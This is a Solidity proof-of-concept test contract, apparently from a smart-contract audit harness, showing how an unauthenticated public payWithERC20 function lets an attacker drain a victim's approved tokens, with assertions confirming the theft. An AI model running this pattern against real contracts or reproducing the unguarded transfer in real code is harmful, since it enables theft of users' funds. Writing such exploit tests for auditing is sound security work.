// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol so it can
        // charge fees during agent creation/update.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker abuses the public, unauthenticated payWithERC20 to pull the
        // victim's approved tokens to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, 1000e18, "attacker did not steal");
        assertEq(victimBefore - mockToken.balanceOf(victim), 1000e18, "victim did not lose");
    }
}
